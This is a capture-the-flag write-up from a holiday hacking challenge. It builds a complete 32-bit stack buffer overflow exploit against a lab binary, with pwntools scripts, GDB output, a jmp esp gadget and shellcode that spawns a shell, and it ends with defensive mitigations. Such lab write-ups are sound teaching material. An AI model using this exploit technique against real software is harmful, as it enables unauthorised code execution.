+++
title = 'Buffer Overflow'
date = 2026-11-30T10:04:54+01:00
draft = false
weight = 16
description = 'Exploit a 32-bit stack buffer overflow with pwntools and GDB, calculate the exact EIP offset, identify a jmp esp gadget, and redirect execution into shellcode.'
summary = 'A guided but complete stack buffer overflow: from the first controlled crash to an interactive shell.'
tags = ['HHC2026']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Ginger Breddie](/characters/buffer-overflow-gingerbreddie.png)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| 3/5 | Ginger Breddie in the Subterranean Chamber has the same program in a test harness, and it takes more input than it should. Finish Poinsettia's Reversing Introduction first, then ride the overflow. |

## NPC mission statement

> You found it? Nice! I dropped the same binary into this harness, and whoa, it accepts more input than any sensible program should.
>
> If you can ride that overflow without wiping out, we may reach the protected status record it keeps hiding.
>
> It'll coach you through it. I'm just here for moral support and, apparently, tubular metaphors.

## Solution

This challenge is a compact introduction to a classic stack buffer overflow. The harness does not ask us to guess a magic string. It guides us through the evidence needed to explain the exploit: identify the architecture, reach the vulnerable function, prove that the return address is overwritten, measure the exact offset, find a stable control-flow gadget, and place shellcode where execution will reach it.

The important values discovered during the investigation are collected here for reference. Each is derived below.

| Observation | Value |
| --- | --- |
| Architecture | `i386`, 32-bit little-endian |
| Destination buffer | 128 bytes |
| Unchecked copy | `strcpy()` |
| Crash signal | `SIGSEGV` / exit code `-11` |
| EIP after the first overflow | `0x41414141` |
| Cyclic value in EIP | `0x6261616b` |
| Offset to saved EIP | 140 bytes |
| First cyclic value at ESP | `0x6261616c` |
| Offset represented at ESP | 144 bytes |
| `func_trampoline` entry | `0x08049213` |
| Actual `jmp esp` instruction | `0x08049220` |

### Initial observations

The platform describes a 512-byte input copied into a 128-byte stack buffer with `strcpy()`. That is enough to form an initial hypothesis:

> Input longer than the local buffer may overwrite the saved frame pointer and return address, allowing control of EIP.

The hypothesis still needs evidence. A crash alone would show memory corruption, but not necessarily control of execution. The learning steps therefore move from a broad overflow to precise control.

![The first learning step establishes the target architecture.](/images/buffer-overflow-1.png)

### Identify the architecture

I started by loading the ELF with pwntools:

```python
from pwn import *

elf = ELF('/opt/target_binary')
print(f'Architecture: {elf.arch}')
```

The output identifies an `i386-32-little` executable. Pwntools also reports no stack canary, no PIE, and an executable stack.

![Pwntools identifies a non-PIE i386 binary with no stack canary.](/images/buffer-overflow-2.png)

Those properties shape the remainder of the exploit:

- saved addresses are four bytes wide;
- addresses must be packed little-endian with `p32()`;
- non-PIE code addresses remain stable between executions;
- the missing canary permits the overwrite to reach the return address undetected; and
- the executable stack permits injected shellcode to run directly.

The security properties are not merely decorative output. They explain why the final exploit can use a fixed `jmp esp` address and execute bytes copied onto the stack.

### Establish the program interface

The next step was to run the binary and preserve its initial output:

```python
from pwn import *

p = process('/opt/target_binary')
print(p.recvall(timeout=2).decode())
```

The process calls itself a **Hardware diagnostic program** and presents three choices:

```text
Available choices:
1. Information
2. Scan Hardware Changes
0. Exit
```

![The target presents itself as a hardware diagnostic program.](/images/buffer-overflow-3.png)

`process()` gives pwntools control over the child's standard input and output. That makes the menu deterministic: each later exploit can reproduce the same route to the vulnerable function before delivering a payload.

### Reach the vulnerable function

The public menu is not the vulnerable path. The challenge reveals a hidden check:

```text
(user_input % 42) == 0
```

Sending `42` satisfies the condition and activates the debug menu. Option `2` then enters `func_block_verification`:

```python
from pwn import *

p = process('/opt/target_binary')
p.sendline(b'42')
p.sendline(b'2')
print(p.recvall(timeout=2).decode(errors='replace'))
```

The resulting transcript confirms both state transitions:

```text
Enter your choice: Debug mode activated.
...
2. Block Verification
...
Enter Blocks to verify:
```

![The value 42 unlocks the debug menu and option 2 reaches block verification.](/images/buffer-overflow-4.png)

This matters because exploit reliability begins before the overflow. The payload is useful only if it reaches the same vulnerable copy on every run.

### Prove the overflow

The source accepts up to 512 bytes while the destination holds 128. `strcpy()` has no destination-length argument and continues until it encounters a null byte. A 200-byte input should therefore cross the local buffer boundary:

```python
from pwn import *

p = process('/opt/target_binary')
p.sendline(b'42')
p.sendline(b'2')
p.sendline(b'A' * 200)
print(p.recvall(timeout=2).decode(errors='replace'))
```

The process terminates with exit code `-11`, which pwntools reports as `SIGSEGV`:

```text
Process '/opt/target_binary' stopped with exit code -11 (SIGSEGV)
[Process crashed - likely hit a segfault]
```

![Two hundred A bytes cause a segmentation fault.](/images/buffer-overflow-5.png)

This supports the overflow hypothesis, but it does not yet establish control of the instruction pointer. The next step is to inspect the crash state.

### Confirm control of EIP with GDB

The platform intercepts `gdb.attach(p)` and records the registers when the process faults:

```python
from pwn import *

p = process('/opt/target_binary')
gdb.attach(p)
p.sendline(b'42')
p.sendline(b'2')
p.sendline(b'A' * 200)
p.recvall(timeout=3)
```

The relevant register values are:

```text
ebx  0x41414141
esp  0xfff71450
ebp  0x41414141
eip  0x41414141
```

![GDB shows that A bytes reached EBP, EIP, and the stack above them.](/images/buffer-overflow-6.png)

ASCII `A` is `0x41`. Seeing `0x41414141` in EIP is therefore stronger evidence than the segmentation fault alone: four bytes under our control became the next instruction address. The remaining problem is precision. Repeated `A` bytes cannot tell us where those four bytes begin.

### Measure the saved EIP offset

Pwntools' `cyclic()` function generates a De Bruijn pattern in which every four-byte subsequence is unique. Replacing the repeated bytes with `cyclic(200)` lets the crash identify the exact position that reached EIP:

```python
from pwn import *

p = process('/opt/target_binary')
gdb.attach(p)
p.sendline(b'42')
p.sendline(b'2')
p.sendline(cyclic(200))
p.recvall(timeout=3)
```

GDB records:

```text
Program received signal SIGSEGV, Segmentation fault.
0x6261616b in ?? ()

eip  0x6261616b
```

![The cyclic pattern places 0x6261616b in EIP.](/images/buffer-overflow-7.png)

The value is passed back to pwntools:

```python
cyclic_find(0x6261616b)
```

```text
140
```

The saved return address therefore begins after exactly 140 bytes:

$$
\text{payload} = \underbrace{\text{padding}}_{140\ \text{bytes}} + \underbrace{\text{new EIP}}_{4\ \text{bytes}} + \text{next-stage data}
$$

Bytes `0..139` are padding. Bytes `140..143` replace the saved EIP.

### Relate ESP to the payload

The same GDB snapshot records `ESP = 0xffba8bb0`. ESP itself is a runtime stack address and changes with ASLR, so applying `cyclic_find()` directly to that address would be meaningless. The useful evidence is the first cyclic word stored *at* ESP:

```text
esp  0xffba8bb0

0xffba8bb0: 0x6261616c  0x6261616d  0x6261616e  0x6261616f
```

```python
cyclic_find(0x6261616c)
```

```text
144
```

![The first cyclic word at ESP corresponds to offset 144.](/images/buffer-overflow-8.png)

Offset 144 is four bytes after the saved EIP offset. This is the layout expected after `ret`: EIP has consumed bytes `140..143`, while ESP points to the bytes immediately following them. If EIP can be redirected to a `jmp esp` instruction, execution will continue at our next-stage data.

### Find a stable `jmp esp` gadget

The challenge points to `func_trampoline`. Looking up the symbol gives the function entry:

```python
from pwn import *

elf = ELF('/opt/target_binary')
print(hex(elf.symbols['func_trampoline']))
```

```text
0x8049213
```

![The ELF symbol table locates func_trampoline at 0x08049213.](/images/buffer-overflow-10.png)

The function address is not yet the answer. It marks the beginning of the function, while the exploit needs the address of the actual `jmp esp` instruction. Disassembly resolves the distinction:

```python
from pwn import *

elf = ELF('/opt/target_binary')
address = elf.symbols['func_trampoline']
print(elf.disasm(address, 16))
```

```text
08049213: 55             push ebp
08049214: 89 e5          mov  ebp, esp
08049216: e8 a2 03 00 00 call 0x80495bd
0804921b: 05 e5 2d 00 00 add  eax, 0x2de5
08049220: ff e4          jmp  esp
```

![Disassembly identifies the actual jmp esp instruction at 0x08049220.](/images/buffer-overflow-11.png)

The correct gadget is `0x08049220`, not the symbol entry `0x08049213`. Jumping to the function entry would execute a prologue and call before reaching the gadget, changing the stack along the way. Jumping directly to `0x08049220` preserves the ESP relationship measured in GDB.

Because the binary is non-PIE, `0x08049220` remains stable between executions. The stack address may vary, but the gadget converts the known code address into a jump to the current ESP value.

### Craft the final payload

The final payload combines the measured offset, the packed gadget address, and i386 shellcode:

```python
from pwn import *

context.arch = 'i386'
p = process('/opt/target_binary')

p.sendline(b'42')
p.sendline(b'2')

payload = (
    b'A' * 140
    + p32(0x08049220)
    + asm(shellcraft.sh())
)

p.sendline(payload)
p.interactive()
```

![The final exploit combines 140 bytes of padding, the gadget, and shellcode.](/images/buffer-overflow-12.png)

The execution sequence is now fully accounted for:

1. `b'A' * 140` fills the local buffer and intervening stack data up to the saved return address.
2. `p32(0x08049220)` writes the gadget in little-endian order as `20 92 04 08`.
3. `ret` pops that value into EIP.
4. `jmp esp` transfers execution to the next byte on the stack.
5. The next byte is the beginning of `asm(shellcraft.sh())`.
6. The shellcode invokes `/bin/sh`.
7. `p.interactive()` keeps standard input and output attached to the shell.

### Final result

The platform opened an interactive shell and displayed **Shell Access Granted**. It then marked every learning step complete.

![The exploit reaches an interactive shell and the platform records 9/9 steps.](/images/buffer-overflow-13.png)

The successful shell verifies more than a controlled crash. It demonstrates the complete control-flow chain: saved EIP overwrite, stable gadget execution, transfer to ESP, and execution of attacker-supplied machine code.

## Customer assessment

**Finding and impact.** The observed shell demonstrates complete control-flow redirection, beyond a simple crash: the payload overwrote EIP, used a stable `jmp esp` gadget and executed stack-resident code. The challenge binary's build properties made that path practical in the lab. This does not imply that the same offsets or gadget would work against another build.

**Recommendation.** Replace the unbounded copy, enforce input lengths and combine stack canaries, PIE, ASLR and a non-executable stack. The detailed [defensive perspective](#defensive-perspective) below maps each missing protection to the exploit stage it would disrupt. Verify the fix by rerunning the original payload against the rebuilt binary and confirming safe rejection.

## NPC closing words

> Shell! Totally tubular. I poked around while you celebrated. There's a status line in its logs:
> 
> BLOCK 4,812 VERIFIED // FABRICATION ARRAY: STANDBY // GUIDANCE BUS: OFFLINE // AUTHORIZATION: PENDING
> 
> Fabrication. Guidance. That's a lot of machine for a pyramid, dude. It's all waiting on one sign-off.
> 
> Still waiting on authorization. Whoever holds that button... I kinda don't want them to press it. Stay curious, surfer.

## Defensive perspective

The exploit depends on several conditions being true at the same time. Removing any one of them changes or breaks the demonstrated chain:

| Weakness or missing mitigation | Role in the exploit | Defensive measure |
| --- | --- | --- |
| Unbounded `strcpy()` | Writes beyond the 128-byte destination | Enforce destination length; use a bounded design and validate input size |
| No stack canary | Allows the corrupted frame to reach `ret` | Compile with stack-protector support |
| Non-PIE executable | Keeps `0x08049220` stable | Build as PIE and use ASLR |
| Executable stack | Allows injected shellcode to run | Mark the stack non-executable with NX/DEP |
| Reusable indirect branch | Redirects execution to attacker-controlled stack data | Apply control-flow protection and reduce useful gadgets |

The useful lesson is not simply that 200 `A` bytes crash a process. It is the progression from observation to control. A defensible exploit writeup should show where each important value came from, what it proves, and which assumption the next step relies on.

## Hints

These hints were recorded in the game badge. Each title opens its original record.

**[Ride a Jump That's Already There](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintBuffer2)** · *From Ginger Breddie*

> You don't have to guess where your input lands. The binary already contains an instruction that jumps to the stack pointer. Point the return address at it, and put your shellcode right behind.


**[Count the Wave](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintBuffer1)** · *From Ginger Breddie*

> Answer the program's setup prompts the same way that unlocked Poinsettia's debug path. Then find exactly how many bytes reach the saved return address: a cyclic pattern turns the crash address into an exact offset.
